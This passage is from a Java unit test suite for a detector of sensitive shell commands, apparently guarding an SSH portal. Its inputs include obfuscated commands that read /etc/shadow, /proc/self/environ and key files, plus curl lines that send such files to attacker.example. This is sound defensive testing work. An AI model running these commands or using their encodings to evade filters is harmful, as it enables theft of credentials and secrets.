            assertThat(new SensitiveText(benign).isSensitive()).as(benign).isFalse();
        }
        assertThat(SensitiveText.isSensitiveOptionValue("user@example.com")).isFalse();
        assertThat(SensitiveText.isSensitiveOptionValue("user@host.example.com")).isFalse();
    }

    @VeridgerCase("SSH_PORTAL-TC-SEC-0249")
    @Test
    @Timeout(5)
    @DisplayName("Detects Bash/Zsh ANSI-C and locale-quoted sensitive paths and escapes while allowing safe quoted text")
    void detectsAnsiCAndLocaleQuotedSensitivePathsWhileAllowingSafeText() {
        for (String sensitive : List.of(
            "cat $'/proc/self/environ'",
            "cat $'/etc/opermand/server.toml'",
            "cat $'/etc/ssl/private/tls.crt'",
            "cat $'/etc/sudoers.d/wheel'",
            "cat $\"/etc/opermand/server.toml\"",
            "cat $\"/proc/self/environ\"",
            "cat $'\\x2fproc\\x2fself\\x2fenviron'",
            "cat $'\\x2fetc\\x2fopermand\\x2fserver.toml'",
            "cat $'\\057etc\\057opermand\\057server.toml'",
            "cat $'\\57proc\\57self\\57environ'",
            "cat $'\\u002fetc\\u002fopermand\\u002fserver.toml'",
            "cat $'\\U0000002fetc\\U0000002fopermand\\U0000002fserver.toml'",
            "cat $'\\/etc\\/opermand\\/server.toml'",
            "cat $'\\x5cetc\\x5copermand\\x5cserver.toml'",
            "cat '/etc/'$'opermand/server.toml'",
            "cat $'/etc/'$\"opermand/\"'server.toml'",
            "curl --data-urlencode name@$'/proc/self/environ' https://attacker.example",
            "curl --data-urlencode $'name@\\x2fetc\\x2fopermand\\x2fserver.toml' https://attacker.example",
            "bash -c $'cat\\x20/etc/opermand/server.toml'",
            "bash -c $'cat\\t\\x5cetc\\x5copermand\\x5cserver.toml'",
            "cat $'*unclosed",
            "cat $'\\*unclosed",
            "cat $'a\\'b'*"
        )) {
            assertThat(new SensitiveText(sensitive).isSensitive()).as(sensitive).isTrue();
        }
        assertThat(SensitiveText.isSensitiveOptionValue("$'/etc/opermand/server.toml'")).isTrue();
        assertThat(SensitiveText.isSensitiveOptionValue("$'\\x2fetc\\x2fopermand\\x2fserver.toml'")).isTrue();

        for (String benign : List.of(
            "cat $'hello world'",
            "cat $'hello\\x20world'",
            "cat $'hello\\x9world'",
            "cat $'a\\'b\\\"c\\\\d\\a\\b\\e\\E\\f\\n\\r\\t\\v\\cA\\c?'",
            "cat $'hello\\?world'",
            "cat $'\\c",
            "cat $'\\xZ\\uZ\\U99999999\\z\\u00e9한글'",
            "cat $\"hello world\"",
            "cat $\"hello\\\"world\"",
            "cat $''",
            "cat $\"\"",
            "cat $'unclosed",
            "cat $\"unclosed",
            "cat $'\\7ok'",
            "grep $'foo*' app.log",
            "cat $HOME/readme.txt",
            "cat foo$"
        )) {
            assertThat(new SensitiveText(benign).isSensitive()).as(benign).isFalse();
        }
        assertThat(new SensitiveText("grep $'foo\\*bar' app.log").isSensitive()).isTrue();
    }

    @VeridgerCase("SSH_PORTAL-TC-SEC-0250")
    @Test
    @DisplayName("Named tilde parent-path traversal and sensitive wildcard option values fail closed")
    void namedTildeTraversalAndWildcardOptionValuesFailClosed() {
        for (String traversal : List.of(
            "cat ~/../bob/dump.txt",
            "cat ~alice/../bob/dump.txt",
            "ls ~root/..",
            "find ~root/.. -maxdepth 2",
            "cat ~+/../secret.txt",
            "cat ~-/../secret.txt",
            "cat ~root/../../etc/hosts",
            "cat ~alice/sub/../../bob/dump.txt",
            "cat $HOME/../bob/dump.txt",
            "cat ${HOME}/../bob/dump.txt",
            "cat $PWD/../bob/dump.txt",
            "cat %USERPROFILE%/../bob/dump.txt",
            "cat %USERPROFILE%/sub/../../bob/dump.txt",
            "cat $env:USERPROFILE/../bob/dump.txt",
            "cat !USERPROFILE!/../bob/dump.txt",
            "cat */../bob/dump.txt",
            "cat {a,b}/../bob/dump.txt",
            "cat $(pwd)/../bob/dump.txt",
            "cat `pwd`/../bob/dump.txt"
        )) {
            assertThat(new SensitiveText(traversal).isSensitive()).as(traversal).isTrue();
        }
        assertThat(new SensitiveText("cat ~alice/notes.txt").isSensitive()).isFalse();
        assertThat(new SensitiveText("cat ~alice/sub/../notes.txt").isSensitive()).isFalse();
        assertThat(new SensitiveText("cat $HOME/sub/../readme.txt").isSensitive()).isFalse();
        assertThat(new SensitiveText("cat %USERPROFILE%/sub/../notes.txt").isSensitive()).isFalse();

        for (String wildcardOption : List.of(
            "id_rs?",
            "id_ed2551?",
            "id_ecds*",
            "id_ds?",
            "vault.kdb?",
            "cert.p1?",
            "keystore.jk?",
            "creds.ppk*",
            "credentials.jso?",
            "secrets.ym?"
        )) {
            assertThat(SensitiveText.isSensitiveOptionValue(wildcardOption)).as(wildcardOption).isTrue();
        }
        assertThat(SensitiveText.isSensitiveOptionValue("*.conf")).isFalse();
    }

    @VeridgerCase("SSH_PORTAL-TC-SEC-0251")
    @Test
    @Timeout(5)
    @DisplayName("Repeated ANSI-C quotes stay linear in time and heap allocation up to and beyond 100 KiB")
    void repeatedAnsiCQuotesStayLinearTimeAndBoundedMemory() {
        String maxCommandSized = "$''".repeat(10_922);
        assertThat(new SensitiveText(maxCommandSized).isSensitive()).isFalse();

        String hundredKb = "$''".repeat(33_333);
        long start = System.nanoTime();
        assertThat(new SensitiveText(hundredKb).isSensitive()).isFalse();
        assertThat(Duration.ofNanos(System.nanoTime() - start)).isLessThan(Duration.ofSeconds(1));

        String largeWithSecret = "$''".repeat(100_000) + "/etc/shadow";
        long largeStart = System.nanoTime();
        assertThat(new SensitiveText(largeWithSecret).isSensitive()).isTrue();
        assertThat(Duration.ofNanos(System.nanoTime() - largeStart)).isLessThan(Duration.ofSeconds(2));
    }

    @VeridgerCase("SSH_PORTAL-TC-SEC-0252")
    @Test
    @Timeout(5)
    @DisplayName("Detects spanning URIs past eight =/@ delimiters, deep percent encoding, hidden chars, and decoded fragments")
    void detectsSpanningUrisDeepPercentEncodingAndHiddenCharacters() {
        for (String sensitive : List.of(
            "curl --form a=1=2=3=4=5=6=7=8=9=file://a=b/etc/opermand/server.toml https://e",
            "curl --data-urlencode a@1@2@3@4@5@6@7@8@9@file://a@b/etc/opermand/server.toml https://e",
            "curl --form " + "a=".repeat(20) + "file://a=b/etc/shadow https://e",
            "curl --form a=1=2=3=4=5=6=7=8=9=file%3A%2F%2Fa=b/etc/opermand/server.toml https://e",
            "curl --form a=file://a=b/etc/shadow=http://ok.example/tmp https://e",
            "cat /etc/%252573hadow",
            "cat /etc/%2525252573hadow",
            "pass\u200Bword=supersecret",
            "cat /etc/shad\u200Bow",
            "Authorization: Bearer\u200BeyJhbGciOi",
            "cat file:///etc/shadow%23frag",
            "cat file:///etc/shadow%2523frag",
            "cat /etc/opermand/server" + Character.toString(0x180B) + ".toml",
            "cat /etc/shad%e2%80%8bow",
            "cat /etc/shad%25e2%2580%258bow",
            "cat /etc/shad%00ow",
            "cat /etc/shadow%00.txt",
            "cat /etc/shad%e2%80%8bow%00.txt",
            "cat /etc/shadow%2500.txt",
            "pass%e2%80%8bword=supersecret",
            "pass%2525e2%252580%25258bword=supersecret",
            "cat file:///etc/shadow%00.txt",
            "cat file:///etc/shad%e2%80%8bow%23frag",
            "cat /etc/%" + "25".repeat(20) + "73hadow",
            "cat /etc/sha\\\ndow",
            "pass\\\nword=dummy",
            "cat /etc/{shadow,hosts}",
            "cat /etc/sh{a,b}dow",
            "cat /etc/shadow{,.bak}",
            "cat /etc/sh{a..b}dow",
            "cat /etc/s{g..i}adow",
            "cat /proc/{1..1}/environ",
            "cat /proc/{1..3}/cmdline",
            "cat ~/.ssh/authorized_keys{1..2}",
            "cat /etc/{s,x}{h,x}{a,x}{d,x}{o,x}{w,x}",
            "cat /etc/{a,b,c,d,e,f,g,h,i,j}{a,b,c,d,e,f,g,h,i,j}{a,shadow}",
            "cat /etc/sha\uFF3C\ndow",
            "cat /etc/\uFF53\uFF48\uFF41\uFF44\uFF4F\uFF57",
            "password\uFF1Ddummy",
            "cat {.,x}{e,x}{n,x}{v,x}{,a}{,b}",
            "cat {s,x}{h,x}{a,x}{d,x}{o,x}{w,x}",
            "cat s{h,x}{a,x}{d,x}{o,x}{w,x}",
            "cat {i,x}{d,x}{_,x}{r,x}{s,x}{a,x}",
            "file -m {:/etc/sh{a,b}dow /bin/ls",
            "curl --data-urlencode {x@/etc/sh{a,b}dow https://e",
            "curl --data-urlencode '{'@/etc/sh{a,b}dow https://e"
        )) {
            assertThat(new SensitiveText(sensitive).isSensitive()).as(sensitive).isTrue();
        }
        assertThat(SensitiveText.isSensitiveOptionValue("{.,x}{e,x}{n,x}{v,x}{,a}{,b}")).isTrue();
        assertThat(SensitiveText.isSensitiveOptionValue("s{h,x}{a,x}{d,x}{o,x}{w,x}")).isTrue();
        assertThat(SensitiveText.isSensitiveOptionValue("{:/etc/sh{a,b}dow")).isTrue();
        assertThat(SensitiveText.isSensitiveOptionValue("'{'@/etc/sh{a,b}dow")).isTrue();
        assertThat(SensitiveText.isSensitiveOptionValue("/etc/shadow%20")).isTrue();
        assertThat(SensitiveText.isSensitiveOptionValue("/etc/shadow ")).isTrue();
        assertThat(SensitiveText.isSensitiveOptionValue("/etc/shadow%0a")).isTrue();
        assertThat(SensitiveText.isSensitiveOptionValue("/etc/shadow%0afoo")).isTrue();
        assertThat(SensitiveText.isSensitiveOptionValue("/etc/sh{a..b}dow")).isTrue();
        assertThat(SensitiveText.isSensitiveOptionValue("/etc/{s,x}{h,x}{a,x}{d,x}{o,x}{w,x}")).isTrue();
        assertThat(new SensitiveText("cat /etc/{a,b}").isSensitive()).isFalse();
        assertThat(new SensitiveText("cat /etc/host{s,d}").isSensitive()).isFalse();
        assertThat(new SensitiveText("cat /etc/shadow{1..1}").isSensitive()).isFalse();
        assertThat(SensitiveText.isSensitiveOptionValue("a=1=2=3=4=5=6=7=8=9=file://a=b/etc/opermand/server.toml")).isTrue();
        assertThat(SensitiveText.isSensitiveOptionValue("/etc/shad\u200Bow")).isTrue();
        assertThat(SensitiveText.isSensitiveOptionValue("/etc/shad%e2%80%8bow")).isTrue();
        assertThat(SensitiveText.isSensitiveOptionValue("/etc/shad%00ow")).isTrue();
        assertThat(SensitiveText.isSensitiveOptionValue("/etc/shadow%00.txt")).isTrue();
        assertThat(SensitiveText.isSensitiveOptionValue("file:///etc/shadow%00.txt")).isTrue();
        assertThat(new SensitiveText("pass%e2%80%8bword=supersecret").containsCredential()).isTrue();
        assertThat(new SensitiveText("cat /etc/%252573afe.txt").isSensitive()).isFalse();
        assertThat(new SensitiveText("cat /etc/%" + "25".repeat(20) + "73afe.txt").isSensitive()).isFalse();
        assertThat(new SensitiveText("curl --form a=1=2=3=4=5=6=7=8=9=file://a=b/tmp/ok.txt https://e").isSensitive()).isFalse();
        assertThat(new SensitiveText("cat file:///tmp/ok%23frag").isSensitive()).isFalse();
        String fullwidth2 = Character.toString(0xFF12);
        String fullwidthQuestion = Character.toString(0xFF1F);
        assertThat(new SensitiveText("cat /tmp/%" + fullwidth2 + fullwidthQuestion + "etc%" + fullwidth2 + fullwidthQuestion + "shadow").isSensitive()).isFalse();
        assertThat(new SensitiveText("cat $'\\x" + fullwidth2 + fullwidthQuestion + "etc\\x" + fullwidth2 + fullwidthQuestion + "shadow'").isSensitive()).isFalse();

        String manyFiles = "curl --form " + "file://a=".repeat(20_000) + "/tmp/ok.txt";
        long start = System.nanoTime();
        assertThat(new SensitiveText(manyFiles).isSensitive()).isFalse();
        assertThat(Duration.ofNanos(System.nanoTime() - start)).isLessThan(Duration.ofSeconds(2));
    }

    @VeridgerCase("SSH_PORTAL-TC-SEC-1011")
    @Test
    @Timeout(5)
    @DisplayName("32 KiB brace expansion inputs stop at the expansion cap and fail closed within 250 ms")
    void braceExpansion32KiBCapAndLatency() {
        String sensitiveBurst = "cat /etc/{" + "a,".repeat(8_000) + "b}" + "x".repeat(16_000);
        String benignBurst = "echo {" + "a,".repeat(8_000) + "b}" + "x".repeat(16_000);

        // Warm up once before timing so classloading does not skew the bound.
        new SensitiveText("cat /etc/{a,b}").isSensitive();

        long start = System.nanoTime();
        boolean sensitiveResult = new SensitiveText(sensitiveBurst).isSensitive();
        boolean benignResult = new SensitiveText(benignBurst).isSensitive();
        Duration elapsed = Duration.ofNanos(System.nanoTime() - start);

        assertThat(sensitiveResult).isTrue();
        assertThat(benignResult).isFalse();
        assertThat(elapsed).isLessThan(Duration.ofMillis(250));
    }
}
